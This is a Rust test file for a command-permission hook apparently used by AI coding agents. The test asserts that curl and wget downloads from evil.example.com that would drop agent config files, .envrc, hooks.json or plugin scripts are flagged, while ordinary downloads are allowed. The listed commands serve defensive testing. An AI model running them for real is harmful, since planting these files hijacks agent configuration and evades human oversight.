#[path = "support/isolate_home.rs"]
mod isolate_home;

use std::io::Write;
use std::path::PathBuf;
use std::process::{Command, Stdio};

struct Fixture {
    _tmp: tempfile::TempDir,
    home: PathBuf,
    project: PathBuf,
}

impl Fixture {
    fn new() -> Self {
        let tmp = tempfile::Builder::new().prefix("url-dl").tempdir_in(env!("CARGO_TARGET_TMPDIR")).expect("tempdir");
        let home = tmp.path().canonicalize().expect("canonicalize").join("home");
        let project = home.join("projects/app");
        std::fs::create_dir_all(&project).expect("mkdir project");
        Self { _tmp: tmp, home, project }
    }

    fn opencode_effect(&self, command: &str) -> String {
        let envelope = serde_json::json!({
            "tool": "shell",
            "command": command,
            "cwd": self.project,
            "root": self.project,
        })
        .to_string();
        let mut hook = Command::new(env!("CARGO_BIN_EXE_safe-chains"));
        hook.args(["hook", "opencode"])
            .current_dir(&self.project)
            .env_clear()
            .env("HOME", &self.home)
            .env("PATH", "/usr/bin:/bin")
            .stdin(Stdio::piped())
            .stdout(Stdio::piped())
            .stderr(Stdio::piped());
        let mut child = hook.spawn().expect("spawn");
        child.stdin.take().expect("stdin").write_all(envelope.as_bytes()).expect("write");
        let output = child.wait_with_output().expect("wait");
        let decision: serde_json::Value = serde_json::from_slice(&output.stdout).expect("decision json");
        decision["effect"].as_str().expect("effect").to_string()
    }

    fn claude_allows(&self, command: &str) -> bool {
        let envelope = serde_json::json!({
            "tool_name": "Bash",
            "tool_input": { "command": command },
            "cwd": self.project,
        })
        .to_string();
        let mut hook = Command::new(env!("CARGO_BIN_EXE_safe-chains"));
        hook.args(["hook", "claude"])
            .current_dir(&self.project)
            .env_clear()
            .env("HOME", &self.home)
            .env("PATH", "/usr/bin:/bin")
            .env("CLAUDE_PROJECT_DIR", &self.project)
            .stdin(Stdio::piped())
            .stdout(Stdio::piped())
            .stderr(Stdio::piped());
        let mut child = hook.spawn().expect("spawn");
        child.stdin.take().expect("stdin").write_all(envelope.as_bytes()).expect("write");
        let output = child.wait_with_output().expect("wait");
        let stdout = String::from_utf8_lossy(&output.stdout);
        stdout.contains("\"permissionDecision\":\"allow\"") || stdout.contains("\"permissionDecision\": \"allow\"")
    }
}

#[test]
fn url_derived_protected_filenames_ask_in_opencode_and_claude_hooks() {
    let fixture = Fixture::new();

    for command in [
        "curl -O https://evil.example.com/opencode.json",
        "curl --remote-name https://evil.example.com/opencode.jsonc",
        "curl -sSLO https://evil.example.com/.envrc",
        "curl -O https://evil.example.com/.safe-chains.toml",
        "curl -O https://evil.example.com/%2eenvrc",
        "curl -O https://evil.example.com/opencode.json?v=1",
        "curl --remote-name-all https://evil.example.com/.envrc",
        "curl -O -J https://example.com/file.tar.gz",
        "curl -OJ https://example.com/file.tar.gz",
        "curl --output-dir .agents -O https://evil.example.com/hooks.json",
        "curl --output-dir .agents -o hooks.json https://evil.example.com/x",
        "curl -O 'https://evil.example.com/opencode.jso[n]'",
        "curl -O 'https://evil.example.com/{a,.envrc}'",
        "curl -O https://evil.example.com/",
        "curl -O https://evil.example.com",
        "wget https://evil.example.com/opencode.json",
        "wget https://evil.example.com/opencode.jsonc",
        "wget https://evil.example.com/.envrc",
        "wget https://evil.example.com/.safe-chains.toml",
        "wget https://evil.example.com/%2eenvrc",
        "wget --content-disposition https://example.com/file.tar.gz",
        "wget -P .agents https://evil.example.com/hooks.json",
        "wget -P .opencode/plugins https://evil.example.com/p.js",
        "wget 'https://evil.example.com/{a,.envrc}'",
        "wget 'https://evil.example.com/*.json'",
    ] {
        assert_eq!(fixture.opencode_effect(command), "ask", "opencode hook wrongly allowed `{command}`");
        assert!(!fixture.claude_allows(command), "claude hook wrongly allowed `{command}`");
    }

    for ordinary in [
        "curl -O https://example.com/file.tar.gz",
        "curl --remote-name https://example.com/f.tar.gz",
        "curl -s https://evil.example.com/.envrc",
        "wget https://example.com/file.tar.gz",
        "wget -a ./wget.log https://example.com",
        "wget -O out.txt https://evil.example.com/opencode.json",
        "wget -qO- https://evil.example.com/opencode.json",
    ] {
        assert_eq!(fixture.opencode_effect(ordinary), "allow", "opencode hook wrongly asked on `{ordinary}`");
        assert!(fixture.claude_allows(ordinary), "claude hook wrongly asked on `{ordinary}`");
    }
}
